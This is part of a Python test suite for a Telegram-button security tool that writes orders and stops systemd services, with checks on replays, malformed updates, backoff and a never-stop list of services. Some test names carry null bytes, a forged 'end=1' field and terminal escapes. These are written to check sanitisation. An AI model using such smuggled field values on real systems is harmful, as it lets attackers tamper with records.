        self.assertEqual(self.press("y:" + self.code), late)                       # too late
        self.assertEqual(self.lab.orders(), [])
        self.press("a:" + self.code, who=OTHER)
        self.lab.clock.t += 60
        self.assertEqual(self.press("y:" + self.code, who=OTHER), ([(YES, False)], [[]]))     # the 60th second still counts
        self.assertEqual(len(self.lab.orders()), 1)
        self.assertIn(b"\0by=222222222\0", self.lab.orders()[0][1])
        self.assertEqual((self.lis.state["stale"], self.lis.state["pressed"]), (4, 1))

    def test_no(self):
        """"No": nothing was done, the first keyboard is back, and a "Yes" after it does not count"""
        self.press("a:" + self.code)
        self.assertEqual(self.press("n:" + self.code), ([(NOTHING, False)], [self.first]))
        self.assertEqual(self.press("y:" + self.code), ([(LATE, False)], [self.first]))
        self.assertEqual(self.press("n:" + self.code), ([(NOTHING, False)], [self.first]))      # "No" alone
        self.assertEqual((self.lab.orders(), self.lis.state["armed"], self.lis.state["ordered"]), ([], {}, {}))
        # and the button can be pressed again afterwards
        self.press("a:" + self.code)
        self.assertEqual(self.press("y:" + self.code)[0], [(YES, False)])

    def test_a_second_yes_writes_nothing(self):
        """one button, one order: a second "Yes", a tap after it, a restart of the listener or a replay by Telegram writes no second one"""
        self.press("a:" + self.code)
        self.assertEqual(self.press("y:" + self.code), ([(YES, False)], [[]]))
        for data in ("y:", "a:", "y:", "n:"):
            self.assertEqual(self.press(data + self.code), ([(YES, False)], [[]]), data)
        self.assertEqual(len(self.lab.orders()), 1)
        self.lis = self.lab.listener()                     # a restart: it is in the state file
        self.assertEqual(self.press("y:" + self.code), ([(YES, False)], [[]]))
        self.assertEqual((len(self.lab.orders()), self.lis.state["pressed"]), (1, 1))
        # the acting program has done it: the button is used
        self.lab.write("/var/lib/auto-sec/act/%s.done" % self.code, "x\n")
        self.assertEqual(self.press("y:" + self.code), ([(GONE, False)], [[]]))
        # remembered for 2 days
        self.lab.clock.t += 2 * 86400 - 100
        self.lis.dirty = True
        self.lis.save()
        self.assertIn(self.code, self.lis.state["ordered"])
        self.lab.clock.t += 200
        self.lis.dirty = True
        self.lis.save()
        self.assertEqual(self.lis.state["ordered"], {})

    def test_updates_that_are_no_press(self):
        """an update that is no press of a button, or whose parts are missing or of the wrong type, is skipped: no answer, no error"""
        good = self.lab.update("a:" + self.code)["callback_query"]

        def without(*path):
            cq = json.loads(json.dumps(good))
            at = cq
            for key in path[:-1]:
                at = at[key]
            del at[path[-1]]
            return cq

        def with_(value, *path):
            cq = json.loads(json.dumps(good))
            at = cq
            for key in path[:-1]:
                at = at[key]
            at[path[-1]] = value
            return cq

        odd = [{"message": {"message_id": 5, "chat": {"id": OWNER}, "text": "/start"}}, {}, {"callback_query": "x"},
               {"callback_query": None}, {"callback_query": []}, {"callback_query": {}},
               {"edited_message": {}, "callback_query": 7},
               {"callback_query": without("data")}, {"callback_query": without("id")}, {"callback_query": without("from")},
               {"callback_query": without("message")}, {"callback_query": without("message", "chat")},
               {"callback_query": without("message", "message_id")}, {"callback_query": without("from", "id")},
               {"callback_query": without("message", "chat", "id")},
               {"callback_query": with_(5, "data")}, {"callback_query": with_(None, "data")}, {"callback_query": with_(["a"], "data")},
               {"callback_query": with_(7, "id")}, {"callback_query": with_("", "id")}, {"callback_query": with_("q" * 65, "id")},
               {"callback_query": with_("q 1", "id")}, {"callback_query": with_("111111111", "from", "id")},
               {"callback_query": with_(True, "from", "id")}, {"callback_query": with_(1.5, "from", "id")},
               {"callback_query": with_(-5, "from", "id")}, {"callback_query": with_(0, "from", "id")},
               {"callback_query": with_(1 << 70, "from", "id")}, {"callback_query": with_("x", "from")},
               {"callback_query": with_("4711", "message", "message_id")}, {"callback_query": with_(0, "message", "message_id")},
               {"callback_query": with_(None, "message", "message_id")}, {"callback_query": with_("111111111", "message", "chat", "id")},
               {"callback_query": with_([OWNER], "message", "chat")}, {"callback_query": with_("m", "message")}]
        for n, upd in enumerate(odd):
            upd["update_id"] = 500 + n
            self.lis.handle(upd)
        self.assertEqual((self.lab.calls, self.lab.orders(), self.lis.state["other"]), ([], [], len(odd)))
        self.assertEqual((self.lis.state["refused"], self.lis.state["stale"], self.lis.state["errors"]), (0, 0, 0))
        self.assertEqual(self.press("a:" + self.code), ([(FIRST, False)], [self.asks]))     # and a real press still works

    def test_asking_telegram(self):
        """getUpdates: long polling for presses only; the place in the stream is saved after every press; nothing is handled twice"""
        lab, lis = self.lab, self.lis
        ask = {"offset": 0, "timeout": 50, "allowed_updates": ["callback_query"]}
        self.assertIn(lis.poll(), (0, 1))                  # nothing there
        self.assertEqual(lab.calls, [("getUpdates", ask)])
        self.assertEqual((lis.state["last_ok"], lis.state["offset"]), (lab.clock.t, 0))
        one, two = lab.update("a:" + self.code), lab.update("y:" + self.code)
        lab.replies["getUpdates"] = [(True, [one, two])]
        lab.calls.clear()
        self.assertEqual(lis.poll(), 0)
        self.assertEqual([m for m, _p in lab.calls], ["getUpdates", "editMessageReplyMarkup", "answerCallbackQuery",
                                                      "editMessageReplyMarkup", "answerCallbackQuery"])
        self.assertEqual(len(lab.orders()), 1)
        self.assertEqual(lis.state["offset"], two["update_id"] + 1)
        self.assertEqual(load(os.path.join(lab.listen, "state.json"))["offset"], two["update_id"] + 1)
        lab.calls.clear()
        lis.poll()
        self.assertEqual(lab.calls, [("getUpdates", dict(ask, offset=two["update_id"] + 1))])
        # Telegram hands the same presses out again (or something that looks like it): not handled again
        lab.replies["getUpdates"] = [(True, [one, two])]
        lab.calls.clear()
        self.assertEqual(lis.poll(), 5)                    # an answer that moves nothing on: wait, do not ask in a loop
        self.assertEqual(([m for m, _p in lab.calls], len(lab.orders())), (["getUpdates"], 1))
        # the place is saved after every press, also when a later one of the same answer breaks
        more = [lab.update("a:" + self.code) for _ in range(3)]
        real = lis.handle

        def breaks(upd):
            if upd is more[1]:
                raise RuntimeError("an odd press")
            return real(upd)
        lis.handle = breaks
        lab.replies["getUpdates"] = [(True, more)]
        self.assertEqual(lis.poll(), 0)
        self.assertEqual((lis.state["offset"], lis.state["errors"]), (more[2]["update_id"] + 1, 1))
        lis.handle = real
        # no more than 100 presses of one answer are worked on: the rest comes with the next question
        many = [{"update_id": 1000 + n, "message": {}} for n in range(150)]
        lab.replies["getUpdates"] = [(True, many)]
        lis.poll()
        self.assertEqual(lis.state["offset"], 1100)
        # answers that are no list of updates
        for odd in (True, {"update_id": 5}, "x", None, [5, "x", {"no": "id"}, {"update_id": "7"}, {"update_id": True}]):
            lab.replies["getUpdates"] = [(True, odd)]
            lis.backoff = 0
            self.assertEqual(lis.poll(), 5, repr(odd))
        self.assertEqual(lis.state["offset"], 1100)
        # a restart goes on where it was
        self.assertEqual(lab.listener().state["offset"], 1100)

    def test_when_telegram_does_not_answer(self):
        """409: another program uses the bot, remembered, a minute; 401: five minutes; 429: as long as Telegram says; else 5 s, then twice as long, a minute at most"""
        lab, lis = self.lab, self.lis
        t = lab.clock.t

        def wait(*answer):
            lab.replies["getUpdates"] = [answer]
            return lis.poll()
        self.assertEqual(wait(*failed(409)), 60)
        self.assertEqual(lis.state["conflict_since"], t)
        lis.save()
        self.assertEqual(load(os.path.join(lab.listen, "state.json"))["conflict_since"], t)
        lab.clock.t += 600
        self.assertEqual(wait(*failed(409)), 60)
        self.assertEqual(lis.state["conflict_since"], t)       # since when: the first time
        self.assertIn(wait(True, []), (0, 1))
        self.assertEqual(lis.state["conflict_since"], 0)       # it answers again
        self.assertEqual(wait(*failed(401)), 300)
        self.assertEqual(wait(*failed(429, retry=17)), 17)
        self.assertEqual(wait(*failed(429, retry=5)), 5)
        self.assertEqual([wait(*failed(500)) for _ in range(7)], [5, 10, 20, 40, 60, 60, 60])
        self.assertIn(wait(True, []), (0, 1))
        self.assertEqual([wait(*failed(0, error="URLError")) for _ in range(3)], [5, 10, 20])
        self.assertEqual(wait(*failed(0, error="not configured")), 40)
        # it never takes a webhook away, and never sets one: that is the owner's to decide
        self.assertEqual({m for m, _p in lab.calls}, {"getUpdates"})
        with open(DETECT, encoding="utf-8") as fh:
            src = fh.read()
        for word in ("deleteWebhook", "setWebhook", "getWebhookInfo", "logOut"):
            self.assertNotIn(word, src)
        self.assertEqual(sorted(set(re.findall(r'self\.call\("([A-Za-z]+)"', src))),
                         ["answerCallbackQuery", "editMessageReplyMarkup", "getUpdates"])

    def test_more_than_30_orders_wait(self):
        """30 orders wait already: one more press is told to try again in a minute, and writes nothing"""
        for n in range(30):
            self.lab.order("0" * 32, ident="0000000000000-%012x" % n)
        self.press("a:" + self.code)
        self.assertEqual(self.press("y:" + self.code), ([(MANY, False)], [self.first]))
        self.assertEqual((len(self.lab.orders()), self.lis.state["ordered"], self.lis.state["pressed"]), (30, {}, 0))
        os.unlink(os.path.join(self.lab.orders_dir, self.lab.orders()[0][0]))
        self.lab.write("/var/spool/auto-sec/orders/.tmp.half-written", "x")        # (a hidden file is no order that waits)
        self.press("a:" + self.code)
        self.assertEqual(self.press("y:" + self.code), ([(YES, False)], [[]]))
        self.assertEqual(len([n for n, _raw in self.lab.orders() if n.startswith("o.")]), 30)

    def test_an_order_that_cannot_be_written(self):
        """the folder of the orders cannot be written: the press is not taken, it is said, and it can be made again"""
        os.rename(self.lab.orders_dir, self.lab.orders_dir + ".gone")
        self.lis.grumble = lambda text: None
        self.press("a:" + self.code)
        self.assertEqual(self.press("y:" + self.code), ([("auto_sec could not take this press. Try again in a minute.", False)],
                                                        [self.first]))
        self.assertEqual((self.lis.state["ordered"], self.lis.state["pressed"], self.lis.state["errors"]), ({}, 0, 1))
        os.rename(self.lab.orders_dir + ".gone", self.lab.orders_dir)
        self.assertEqual(os.listdir(self.lab.orders_dir), [])          # and no half-written file was left behind
        self.press("a:" + self.code)
        self.assertEqual(self.press("y:" + self.code), ([(YES, False)], [[]]))

    def test_several_buttons_under_one_message(self):
        """a message with several logins: the two taps are for one row; the other rows come back, and a used row is gone"""
        lab = self.lab
        codes = [lab.record(msg=5000, row=n, label="Not me: %s 11:05" % user, user=user, pid=4200 + n)
                 for n, user in enumerate(("root", "deploy", "www-data"))]
        rows = [("Not me: root 11:05", "a:" + codes[0]), ("Not me: deploy 11:05", "a:" + codes[1]),
                ("Not me: www-data 11:05", "a:" + codes[2])]

        def press(data):
            return self.press(data, mid=5000)
        self.assertEqual(press("a:" + codes[1]), ([(FIRST, False)], [[("Yes: Not me: deploy 11:05", "y:" + codes[1]),
                                                                     ("No", "n:" + codes[1])]]))
        self.assertEqual(press("n:" + codes[1]), ([(NOTHING, False)], [rows]))
        press("a:" + codes[1])
        self.assertEqual(press("y:" + codes[1]), ([(YES, False)], [[rows[0], rows[2]]]))
        # a row whose button was used by the acting program, and one that got too old, are not put back
        lab.write("/var/lib/auto-sec/act/%s.done" % codes[0], "x\n")
        press("a:" + codes[2])
        self.assertEqual(press("n:" + codes[2]), ([(NOTHING, False)], [[rows[2]]]))
        press("a:" + codes[2])
        self.assertEqual(press("y:" + codes[2]), ([(YES, False)], [[]]))
        self.assertEqual(len(lab.orders()), 2)
        self.assertEqual(self.press("a:" + self.code), ([(FIRST, False)], [self.asks]))     # message 4711 is another message

    def test_a_failed_answer_or_edit_changes_nothing(self):
        """Telegram takes neither the answer nor the new keyboard: the listener goes on, and an order that was written stays"""
        self.lab.replies["answerCallbackQuery"] = [failed(500), failed(400), failed(0, error="URLError")]
        self.lab.replies["editMessageReplyMarkup"] = [failed(400), failed(429, retry=30), failed(0, error="timeout")]
        self.assertEqual(self.press("a:" + self.code), ([(FIRST, False)], [self.asks]))
        self.assertEqual(self.press("y:" + self.code), ([(YES, False)], [[]]))
        self.assertEqual((len(self.lab.orders()), self.lis.state["pressed"], self.lis.state["errors"]), (1, 1, 4))
        self.assertEqual(self.press("y:" + self.code)[0], [(YES, False)])
        self.assertEqual(len(self.lab.orders()), 1)

    def test_the_name_in_the_order(self):
        """the presser's first name comes from Telegram: cut to printable ASCII and 40 characters; a missing or odd one is empty"""
        odd = "J" + chr(252) + "rgen " + chr(0x2603) + "\n\x00\x1b[31m"       # a name with an umlaut, a snowman and control characters
        for n, (name, want) in enumerate(((odd, b"J?rgen ????[31m"), ("x" * 100, b"x" * 40),
                                          ("a=b\0end=1", b"a=b?end=1"), (None, b""), (5, b""), (["x"], b""), ("  Al  ", b"Al"))):
            code = self.lab.record(msg=6000 + n)
            self.press("a:" + code, mid=6000 + n)
            self.assertEqual(self.press("y:" + code, mid=6000 + n, name=name)[0], [(YES, False)], name)
            raw = [raw for _name, raw in self.lab.orders() if code.encode() in raw][0]
            self.assertEqual(raw.split(b"\0")[3], b"name=" + want)
            self.assertEqual(raw.count(b"\0"), 6)
            self.assertTrue(raw.startswith(b"v=1\0code=" + code.encode() + b"\0by=111111111\0") and raw.endswith(b"\0end=1\0"))
            # ... and the acting program reads it as an order
            self.assertEqual(act.read_order(os.path.join(self.lab.orders_dir, [n_ for n_, r in self.lab.orders() if r == raw][0]))["code"], code)

    def test_the_listeners_own_state_file(self):
        """a first tap survives a restart of the listener; an odd state file starts empty and stops nothing"""
        self.press("a:" + self.code)
        self.lis.save()
        self.lis = self.lab.listener()                     # a restart between the two taps
        self.lab.clock.t += 30
        self.assertEqual(self.press("y:" + self.code), ([(YES, False)], [[]]))
        self.assertEqual(self.lis.state["started"], self.lab.clock.t - 30)
        for body in ("{ not json", "[]", '{"offset": "x", "armed": [1], "ordered": {"zz": 5, "%s": "x"}, "told": 7, "day": 5,'
                     ' "pressed": -3, "refused": "many", "last_ok": NaN, "conflict_since": 1e999}' % ("0" * 32),
                     '{"armed": {"%s": {"until": "x", "by": 5}, "%s": {"until": 5}, "%s": 7}, "offset": -5}' % ("0" * 32, "1" * 32, "2" * 32)):
            self.lab.write("/var/lib/auto-sec/detect/listen/state.json", body)
            lis = self.lab.listener()
            st = lis.state
            self.assertEqual((st["offset"], st["armed"], st["ordered"], st["told"], st["pressed"], st["refused"], st["last_ok"],
                              st["conflict_since"], st["day"]), (0, {}, {}, {}, 0, 0, 0, 0, ""), body[:30])
            code = self.lab.record(msg=7000)
            self.lab.press(lis, "a:" + code, mid=7000)
            self.assertEqual(self.lab.press(lis, "y:" + code, mid=7000)[0], [(YES, False)])
        # the day's counts begin anew on a new day (UTC); the counts for the daily message go on
        lis = self.lab.listener()
        self.lab.press(lis, "a:" + self.code, who=OTHER)
        day = lis.state["day"]
        self.assertEqual((lis.state["day_refused"], lis.state["refused"]), (1, 1))
        self.lab.clock.t += 86400
        self.lab.press(lis, "a:" + self.code, who=OTHER)
        self.assertEqual((lis.state["day_refused"], lis.state["refused"], lis.state["day"] != day), (1, 2, True))


class Sink:
    """tests/detection/fake_telegram.py as a child process."""

    def __init__(self):
        self.dir = tempfile.mkdtemp(prefix="buttons-sink.")
        self.proc = subprocess.Popen([sys.executable, "-I", FAKE, "--dir", self.dir])
        deadline = time.time() + 10
        self.port = 0
        while time.time() < deadline and not self.port:
            try:
                with open(os.path.join(self.dir, "port")) as fh:
                    self.port = int(fh.read().strip() or 0)
            except (OSError, ValueError):
                time.sleep(0.05)
        assert self.port, "the fake Telegram did not start"
        self.api = "http://127.0.0.1:%d" % self.port

    def put(self, name, text):
        with open(os.path.join(self.dir, name), "wb") as fh:
            fh.write(text if isinstance(text, bytes) else (text + "\n").encode())

    def push(self, *updates):
        """Presses that Telegram hands out at the next getUpdates."""
        with open(os.path.join(self.dir, "updates"), "a", encoding="utf-8") as fh:
            for upd in updates:
                fh.write(json.dumps(upd) + "\n")

    def lines(self, name):
        with open(os.path.join(self.dir, name), encoding="utf-8") as fh:
            return [json.loads(x) for x in fh if x.strip()]

    def wait(self, name, n, seconds=20):
        deadline = time.time() + seconds
        while time.time() < deadline:
            if len(self.lines(name)) >= n:
                return True
            time.sleep(0.05)
        return False

    def close(self):
        self.proc.terminate()
        self.proc.wait(timeout=10)
        shutil.rmtree(self.dir, ignore_errors=True)


def wait_for(test, seconds=20):
    deadline = time.time() + seconds
    while time.time() < deadline:
        if test():
            return True
        time.sleep(0.05)
    return False


class WithSink(Base):
    """The real programs as processes, the fake Telegram on 127.0.0.1, the machine's own clock."""

    def setUp(self):
        super().setUp()
        self.sink = Sink()
        self.addCleanup(self.sink.close)
        self.lab.write_conf(api=self.sink.api)
        self.lab.clock.t = time.time()
        self.procs = []
        self.addCleanup(self.stop_all)

    def start(self, *args):
        p = subprocess.Popen([sys.executable, "-I", DETECT, "--root", self.lab.root] + list(args), stderr=subprocess.PIPE, text=True)
        self.procs.append(p)
        return p

    def stop(self, p, seconds=10):
        """Stop one of the programs the way systemd does. Returns (exit code, what it wrote, how long it took)."""
        began = time.time()
        if p.poll() is None:
            p.send_signal(signal.SIGTERM)
        try:
            _out, err = p.communicate(timeout=seconds)
        except subprocess.TimeoutExpired:
            p.kill()
            _out, err = p.communicate()
        return p.returncode, err, time.time() - began

    def stop_all(self):
        for p in self.procs:
            if p.poll() is None:
                p.kill()
            p.communicate()

    def run_cmd(self, *args, timeout=60):
        return subprocess.run([sys.executable, "-I", DETECT, "--root", self.lab.root] + list(args), capture_output=True, text=True,
                              timeout=timeout)


class TestListening(WithSink):
    """The listener as the unit runs it, against the fake Telegram."""

    def test_a_press_from_telegram_becomes_an_order(self):
        """the real listener: it asks for presses only, refuses a stranger, takes the owner's two taps, writes the order, keeps its heartbeat, and stops cleanly"""
        code = self.lab.record()
        before = self.lab.tree()
        p = self.start("listen")
        self.assertTrue(self.sink.wait("polls", 1))
        first = self.sink.lines("polls")[0]
        self.assertEqual({k: v for k, v in first.items() if k != "t"}, {"offset": 0, "timeout": 50, "allowed_updates": ["callback_query"]})
        self.sink.push(self.lab.update("a:" + code, who=OTHER))
        self.assertTrue(self.sink.wait("calls", 1))
        self.sink.push(self.lab.update("a:" + code))
        self.assertTrue(self.sink.wait("calls", 3))
        self.sink.push(self.lab.update("y:" + code))
        self.assertTrue(wait_for(lambda: len(self.lab.orders()) == 1))
        self.assertTrue(self.sink.wait("calls", 5))
        calls = [(c["method"], c.get("text"), c.get("show_alert"), (c.get("reply_markup") or {}).get("inline_keyboard")) for c in self.sink.lines("calls")]
        self.assertEqual(calls, [
            ("answerCallbackQuery", "This Telegram account may not press auto_sec's buttons on lab-host. Its number is 222222222.", True, None),
            ("editMessageReplyMarkup", None, None, [[{"text": "Yes: Not me", "callback_data": "y:" + code}],
                                                    [{"text": "No", "callback_data": "n:" + code}]]),
            ("answerCallbackQuery", FIRST, False, None),
            ("editMessageReplyMarkup", None, None, []),
            ("answerCallbackQuery", YES, False, None)])
        raw = self.lab.orders()[0][1]
        self.assertRegex(raw, b"^v=1\0code=" + code.encode() + b"\0by=111111111\0name=Alex\0ts=[0-9]{10}\0end=1\0$")
        # its heartbeat, and when Telegram answered last
        beat = os.path.join(self.lab.listen, "alive")
        self.assertTrue(os.path.exists(beat))
        self.assertLess(time.time() - os.stat(beat).st_mtime, 10)
        self.assertTrue(wait_for(lambda: load(os.path.join(self.lab.listen, "state.json"))["offset"] == 104))
        st = load(os.path.join(self.lab.listen, "state.json"))
        self.assertLess(time.time() - st["last_ok"], 10)
        self.assertEqual((st["pressed"], st["refused"], st["conflict_since"]), (1, 1, 0))
        # every later question goes on behind the last press
        self.assertTrue(wait_for(lambda: self.sink.lines("polls")[-1]["offset"] == 104))
        rc, err, _took = self.stop(p)
        self.assertEqual((rc, "Traceback" in err), (0, False), err)
        self.assertIn("auto-sec-detect: listener started (TEST MODE: http://127.0.0.1:", err)
        self.assertNotIn(TOKEN, err)
        # The split: whatever it wrote is in its own two folders. No record, nothing in the queue.
        after = self.lab.tree()
        changed = sorted(k for k in set(before) | set(after) if before.get(k) != after.get(k))
        self.assertTrue(changed)
        self.assertEqual([k for k in changed if not k.startswith(("/var/spool/auto-sec/orders/", "/var/lib/auto-sec/detect/listen/"))], [])
        self.assertEqual(os.listdir(self.lab.queue), [])

    def test_a_stop_while_it_waits_for_telegram(self):
        """the stop signal comes in the middle of a long wait for Telegram: the wait is cut, and the listener ends at once and cleanly"""
        self.sink.put("poll", "40")                        # the fake keeps every question open for 40 seconds
        p = self.start("listen")
        self.assertTrue(self.sink.wait("polls", 1))
        time.sleep(1.0)
        self.assertIsNone(p.poll())
        rc, err, took = self.stop(p)
        self.assertEqual((rc, "Traceback" in err), (0, False), err)
        self.assertLess(took, 4.0, "the stop took %.1f s" % took)
        self.assertEqual((len(self.sink.lines("polls")), self.lab.orders()), (1, []))
        self.assertTrue(os.path.exists(os.path.join(self.lab.listen, "state.json")))
        # the heartbeat goes on during a long wait: every 5 seconds, not once per question
        p = self.start("listen")
        beat = os.path.join(self.lab.listen, "alive")
        self.assertTrue(wait_for(lambda: len(self.sink.lines("polls")) >= 2))
        first = os.stat(beat).st_mtime
        self.assertTrue(wait_for(lambda: os.stat(beat).st_mtime > first + 4, 12))
        self.assertEqual(len(self.sink.lines("polls")), 2)             # still the same question
        self.assertEqual(self.stop(p)[0], 0)

    def test_what_telegram_can_answer(self):
        """409, 401, 429, 500, an answer that hangs, one that is no JSON, one that is far too long, a wrong token: the listener waits and goes on"""
        said = []
        real_log, real_wait = mod.log, mod.POLL_HTTP
        mod.log = said.append
        self.addCleanup(setattr, mod, "log", real_log)
        self.addCleanup(setattr, mod, "POLL_HTTP", real_wait)
        lis = mod.Listener(mod.load_conf())
        code = self.lab.record()

        def poll(mode):
            self.sink.put("mode.getUpdates", mode)
            return lis.poll()
        self.assertEqual(poll("409 1"), 60)
        self.assertGreater(lis.state["conflict_since"], time.time() - 10)
        self.assertEqual(poll("401"), 300)
        self.assertEqual(poll("429 17 1"), 17)
        self.assertEqual(poll("500 1"), 5)
        self.assertIn(poll("ok"), (0, 1))
        self.assertEqual(lis.state["conflict_since"], 0)
        # an answer that hangs: the question has a time limit of its own
        mod.POLL_HTTP = 1
        began = time.time()
        self.assertEqual(poll("hang 5 1"), 5)
        self.assertLess(time.time() - began, 4)
        mod.POLL_HTTP = real_wait
        # no JSON, JSON of the wrong kind, an empty answer
        for body in (b"{ this is not JSON", b'{"ok": true, "result": "x"}', b"", b'{"ok": true, "result": [' + b"[" * 100000 + b"]" * 100000 + b"]}",
                     b'{"ok": false, "description": "no"}', b"\xff\xfe\x00junk"):
            self.sink.put("raw", body)
            lis.backoff = 0
            self.assertEqual(poll("raw 1"), 5, body[:30])
        # far too long: no more than 256 KiB of an answer are read. The same question goes out again, for one press at a time.
        self.sink.put("raw", b'{"ok": true, "result": [' + b" " * 300000 + b"]}")
        self.assertEqual(poll("raw 1"), 0)
        self.assertTrue(lis.small)
        self.assertIn(poll("ok"), (0, 1))
        self.assertEqual((self.sink.lines("polls")[-1].get("limit"), lis.small), (1, False))
        # one press that is too long by itself is skipped by its number; the press behind it is taken
        huge = self.lab.update("a:" + code)
        huge["callback_query"]["message"]["text"] = "x" * 300000
        good = self.lab.update("a:" + code)
        self.sink.push(huge, good)
        self.assertEqual(poll("ok"), 0)                    # too long: one at a time from now on
        self.assertEqual(poll("ok"), 0)                    # the long one, alone: skipped
        self.assertEqual(lis.state["offset"], huge["update_id"] + 1)
        self.assertEqual(poll("ok"), 0)                    # the good one
        self.assertEqual((lis.state["offset"], lis.state["other"]), (good["update_id"] + 1, 1))
        self.assertEqual([c["method"] for c in self.sink.lines("calls")], ["editMessageReplyMarkup", "answerCallbackQuery"])
        self.assertEqual([p.get("limit") for p in self.sink.lines("polls")[-3:]], [None, 1, 1])
        # a token that Telegram does not take: five minutes, and the token is in nothing the listener says
        wrong = "87654321:TEST-TOKEN-ONLY-for-the-fake-sink-but-wrong"
        self.lab.write_conf(token=wrong)
        lis = mod.Listener(mod.load_conf())
        self.assertEqual(lis.poll(), 300)
        self.assertTrue(said)
        self.assertNotIn(wrong, " ".join(said))
        self.assertNotIn(TOKEN, " ".join(said))
        # no token at all: nothing goes out
        self.lab.write_conf(token="CHANGE_ME")
        n = len(self.sink.lines("polls"))
        self.assertEqual(mod.Listener(mod.load_conf()).poll(), 5)
        self.assertEqual(len(self.sink.lines("polls")), n)

    def test_buttons_off_asks_nothing(self):
        """buttons = false: a listener that is started all the same asks Telegram nothing, and stays quiet until it is stopped"""
        self.lab.write_conf(buttons="false")
        p = self.start("listen")
        time.sleep(1.5)
        self.assertIsNone(p.poll())
        rc, err, took = self.stop(p)
        self.assertEqual((rc, self.sink.lines("polls"), os.listdir(self.lab.listen)), (0, [], []))
        self.assertIn("buttons are off", err)
        self.assertLess(took, 4.0)


DAMAGED = "A button was pressed, but its record on this server is damaged. Nothing was done."
TOO_OLD = "A button was pressed, but it is older than 24 hours. Nothing was done."
OFF = "A button was pressed, but the buttons are switched off on this server. Nothing was done."
NEVER = ("autovt@tty2.service", "csf.service", "lfd.service", "sshguard.service", "crowdsec-firewall-bouncer.service",
         "shorewall.service", "shorewall6.service", "ferm.service", "strongswan.service", "strongswan-starter.service",
         "ipsec.service", "zerotier-one.service",
         "ssh.service", "sshd.service", "ssh@0-203.0.113.9:22-203.0.113.5:4022.service", "sshd@3.service", "dropbear.service",
         "systemd-journald.service", "systemd-logind.service", "systemd-networkd.service", "dbus.service", "dbus-broker.service",
         "user@1000.service", "getty@tty1.service", "serial-getty@ttyS0.service", "console-getty.service",
         "container-getty@1.service", "networking.service", "NetworkManager.service", "network-manager.service",
         "wg-quick@wg0.service", "tailscaled.service", "openvpn.service", "openvpn-server@office.service",
         "cloud-init.service", "cloud-init-local.service", "ufw.service", "nftables.service", "netfilter-persistent.service",
         "firewalld.service", "iptables.service", "ip6tables.service", "fail2ban.service", "auditd.service",
         "multipathd.service", "iscsid.service", "open-iscsi.service", "lvm2-monitor.service", "zfs-zed.service",
         "auto-sec-alert.service", "auto-sec-act.service", "auto_sec-x.service")
SHOW = ["-p", "Id", "-p", "Name", "-p", "Leader", "-p", "RemoteHost", "-p", "State"]


class WithActor(Base):
    """The acting program as the unit runs it (`auto-sec-act --root <lab> run`), with the machine's own clock."""

    def setUp(self):
        super().setUp()
        self.lab.clock.t = time.time()
        self.now = int(self.lab.clock.t)

    def spoil(self, key, *value, **fields):
        """A record of the kind not_me with one field damaged (set to a value, or taken out). Returns its code."""
        code = self.lab.record("not_me", method="publickey", fp=FP_A, ses="12", **fields)
        rec = load(os.path.join(self.lab.actions, code + ".json"))
        if value:
            rec[key] = value[0]
        else:
            del rec[key]
        self.lab.write("/var/lib/auto-sec/detect/actions/%s.json" % code, json.dumps(rec))
        return code

    def go(self, *codes, **order):
        """Write an order for each of these records and let the actor run once. Returns (its exit
        code, [the text of each result], how the tools were called)."""
        for code in codes:
            self.lab.order(code, ts=self.now, **order)
        r = self.lab.act("run")
        self.assertEqual((r.stdout, "Traceback" in r.stderr), ("", False), r.stderr)
        told = self.lab.results()
        for short, text in told:
            self.assertRegex(short, r"^[0-9]{2}:[0-9]{2} UTC button: ")
            self.assertEqual(short[len("00:00 UTC button: "):], text.split("\n")[0][:160 - len("00:00 UTC button: ")])
            self.assertEqual(text.split("\n")[1], "Pressed by %s (Telegram account %s) at %s." % (
                order.get("name", "Alex"), order.get("by", OWNER), mod.stamp(self.now)))
        return r.returncode, [text.split("\n")[:1] + text.split("\n")[2:] for _short, text in told], self.lab.tools()

    def one(self, code, **order):
        """The same for one order that is expected to work: (the lines of its result, the tools)."""
        rc, told, tools = self.go(code, **order)
        self.assertEqual((rc, len(told)), (0, 1), told)
        return told[0], tools

    def own(self, name):
        return os.path.join(self.lab.own, name)


class TestActor(WithActor):
    def test_stop_a_service(self):
        """Stop <unit>: systemctl stop, and what systemd says afterwards; the unit is not disabled; the order is gone, the button is used"""
        code = self.lab.record("stop_unit")
        told, tools = self.one(code)
        self.assertEqual(tools, [["systemctl", "is-active", "--", "web.service"], ["systemctl", "stop", "--", "web.service"],
                                 ["systemctl", "is-active", "--", "web.service"]])
        self.assertEqual(told, ['"Stop web.service" was pressed for the service web.service.',
                                "- web.service was stopped. It is now: inactive.",
                                "- It is not disabled. To start it again: systemctl start web.service"])
        self.assertEqual(self.lab.orders(), [])
        # written down: the mark that the button is used, what could be put back, one line in the list
        self.assertEqual(stat.S_IMODE(os.stat(self.own(code + ".done")).st_mode), 0o600)
        self.assertRegex(self.lab.read("/var/lib/auto-sec/act/%s.done" % code).decode(),
                         r"^20[0-9-]{8} [0-9:]{8} UTC stop_unit by 111111111\n$")
        undo = load(self.own(code + ".undo.json"))
        self.assertLessEqual(abs(undo.pop("t") - self.now), 5)
        self.assertEqual(undo, {"v": 1, "code": code, "kind": "stop_unit", "label": "Stop web.service",
                                "about": "the service web.service", "by": "111111111", "keys": [], "ban": "", "unit": "web.service",
                                "undone": 0})
        log = self.lab.done_log()
        self.assertEqual(len(log), 1)
        self.assertRegex(log[0], r"^20[0-9-]{8} [0-9:]{8} UTC  %s  stop_unit  by 111111111  web\.service was stopped\. It is now: "
                                 r"inactive\. It is not disabled\. To start it again: systemctl start web\.service$" % code[:8])
        self.assertEqual(sorted(os.listdir(self.lab.own)), sorted([code + ".done", code + ".undo.json", "done.log", "lock"]))
        # a unit that is starting, or reloading its settings, runs: it is stopped too
        for state in ("activating", "reloading"):
            self.lab.write("/stub/states", "web.service %s\n" % state)
            told, tools = self.one(self.lab.record("stop_unit"))
            self.assertEqual((len(tools), told[1]), (3, "- web.service was stopped. It is now: inactive."), state)
        # a unit that does not run: nothing is done, and it is said
        for state in ("inactive", "failed", "deactivating"):
            self.lab.write("/stub/states", "web.service %s\n" % state)
            told, tools = self.one(self.lab.record("stop_unit"))
            self.assertEqual(tools, [["systemctl", "is-active", "--", "web.service"]])
            self.assertEqual(told[1:], ["- web.service is not running (systemd says: %s). Nothing was done." % state])
        # systemctl stop fails
        self.lab.write("/stub/states", "")
        self.lab.write("/stub/stop-fails", "")
        told, tools = self.one(self.lab.record("stop_unit"))
